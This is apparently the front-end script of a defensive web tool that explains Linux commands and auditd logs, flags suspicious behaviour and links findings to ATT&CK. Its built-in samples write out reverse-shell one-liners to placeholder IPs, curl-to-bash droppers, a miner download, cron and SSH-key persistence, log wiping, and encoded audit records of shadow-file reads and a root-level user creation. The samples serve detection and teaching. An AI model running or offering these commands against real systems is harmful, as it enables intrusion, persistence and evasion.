import { explainLinux } from "../lib/linuxcmd.js";
import { $, copyButton, empty, h, live, pill, pivotLinks } from "../ui.js";

const hex = (s) => [...new TextEncoder().encode(s)].map((b) => b.toString(16).padStart(2, "0").toUpperCase()).join("");
const b64 = (s) => btoa(String.fromCharCode(...new TextEncoder().encode(s)));

const SAMPLES = {
  revshell: () =>
    [
      "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1",
      "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.12 9001 > /tmp/f",
      `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("203.0.113.50",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call(["/bin/sh","-i"])'`,
      `echo ${b64("sh -i >& /dev/udp/198.51.100.12/53 0>&1")} | base64 -d | bash`,
      "socat exec:'bash -li',pty,stderr tcp:203.0.113.50:8443",
    ].join("\n"),
  dropper: () =>
    [
      "curl -fsSL http://198.51.100.7/init.sh | sudo bash",
      "wget -q http://files.example.net/kworker -O /tmp/.kw && chmod +x /tmp/.kw && nohup /tmp/.kw -c pool.example.org:3333 &",
      '(crontab -l 2>/dev/null; echo "*/10 * * * * curl -s http://198.51.100.7/init.sh | sh") | crontab -',
      'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyForTrainingOnly opsuser@build01.example" >> /root/.ssh/authorized_keys',
      "chattr +i /root/.ssh/authorized_keys",
      "systemctl enable --now kworker-update.service",
      "unset HISTFILE; history -c; rm -f /var/log/auth.log",
    ].join("\n"),
  auditd: () => {
    const cmd = "curl -s http://203.0.113.80/s.sh | bash";
    return [
      "type=SYSCALL msg=audit(1797761220.412:9021): arch=c000003e syscall=59 success=yes exit=0 ppid=2211 pid=2240 auid=1001 uid=33 comm=\"sh\" exe=\"/usr/bin/dash\" key=\"exec\"",
      `type=EXECVE msg=audit(1797761220.412:9021): argc=3 a0="sh" a1="-c" a2=${hex(cmd)}`,
      `type=PROCTITLE msg=audit(1797761220.412:9021): proctitle=${hex(`sh\0-c\0${cmd}`)}`,
      'type=EXECVE msg=audit(1797761241.003:9030): argc=3 a0="cat" a1="/etc/shadow" a2="/etc/passwd"',
      `type=PROCTITLE msg=audit(1797761262.870:9041): proctitle=${hex("useradd\0-o\0-u\0" + "0\0-M\0svc-backup")}`,
    ].join("\n");
  },
};

const root = document.body.dataset.root ?? "./";
const SEV = { high: 0, medium: 1, low: 2, info: 3 };

function summary(r) {
  return [`${r.lines.length} command${r.lines.length === 1 ? "" : "s"}`, `${r.findings.length} finding${r.findings.length === 1 ? "" : "s"}`]
    .concat(["high", "medium", "low"].filter((s) => r.counts[s]).map((s) => `${r.counts[s]} ${s}`))
    .join(" · ");
}

function asText(r) {
  return r.lines
    .map((l) =>
      [
        `${l.time ? `[${l.time}] ` : ""}${l.line}`,
        ...l.parts.filter((p) => p.explain).map((p) => `  ${p.via ? `${p.via} ` : ""}${p.command}: ${p.explain}`),
        ...l.findings.map((f) => `  [${f.severity}] ${f.title}${f.attack ? ` (${f.attack})` : ""}: ${f.match}`),
        ...l.decoded.map((d) => `  Base64 decodes to: ${d.text}`),
      ].join("\n"),
    )
    .join("\n\n");
}

function attackLink(id) {
  return id ? h("a", { href: `${root}tools/mitre-attack-lookup/#${id}` }, id) : "–";
}

function findingsTable(findings) {
  const sorted = [...findings].sort((a, b) => SEV[a.severity] - SEV[b.severity]);
  return h(
    "div.table-wrap",
    {},
    h(
      "table.data",
      {},
      h("thead", {}, h("tr", {}, h("th", {}, "Severity"), h("th", {}, "Area"), h("th", {}, "Finding"), h("th", {}, "ATT&CK"))),
      h(
        "tbody",
        {},
        sorted.map((f) =>
          h(
            "tr",
            {},
            h("td", {}, pill(f.severity)),
            h("td.mono", {}, f.binary),
            h(
              "td",
              {},
              h("strong", {}, f.title),
              h("br"),
              f.explanation,
              h("br"),
              h("code.mono", {}, f.match.length > 160 ? `${f.match.slice(0, 160)}…` : f.match),
              f.binary === "network" ? [" ", pivotLinks(f.match, /^\d+\.\d+\.\d+\.\d+$/.test(f.match) ? "ip" : "url")] : null,
            ),
            h("td.mono", {}, attackLink(f.attack)),
          ),
        ),
      ),
    ),
  );
}

function partsList(parts) {
  const known = parts.filter((p) => p.command);
  if (!known.length) return null;
  return h(
    "ol.parts",
    {},
    known.map((p) =>
      h("li", {}, p.via ? h("span.hint", {}, `${p.via} `) : null, h("code.mono", {}, p.command), p.sudo ? [" ", pill("medium", "sudo")] : null, p.explain ? ` — ${p.explain}` : h("span.hint", {}, " — no description for this program")),
    ),
  );
}

function lineCard(l, i) {
  return h(
    "div.panel",
    {},
    h("div.toolbar.top", {}, h("h2", {}, `Command ${i + 1}`), l.source !== "command" ? h("span.hint", {}, `from ${l.source}${l.time ? ` at ${l.time}` : ""}`) : null, h("span.spacer"), copyButton(l.line)),
    h("pre.output", {}, l.line),
    partsList(l.parts),
    l.decoded.map((d) => h("div.stack", {}, h("p.hint", {}, "Base64 payload decodes to:"), h("pre.output", {}, d.text))),
    l.findings.length ? findingsTable(l.findings) : empty("Nothing suspicious recognised in this command."),
  );
}

function render() {
  const raw = $("#input").value;
  if (!raw.trim()) {
    $("#results").replaceChildren(empty("Paste one or more Linux commands or auditd records above, or load a sample."));
    return;
  }
  const r = explainLinux(raw);
  if (!r.lines.length) {
    $("#results").replaceChildren(empty("No commands found (comment lines and non-EXECVE audit records are skipped)."));
    return;
  }
  $("#results").replaceChildren(h("div.toolbar.top", {}, h("p.hint", {}, summary(r)), h("span.spacer"), copyButton(() => asText(r), "Copy findings")), ...r.lines.map(lineCard));
}

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample]();
    render();
  }),
);
$("#clear").addEventListener("click", () => {
  $("#input").value = "";
  render();
});
live([$("#input")], render);
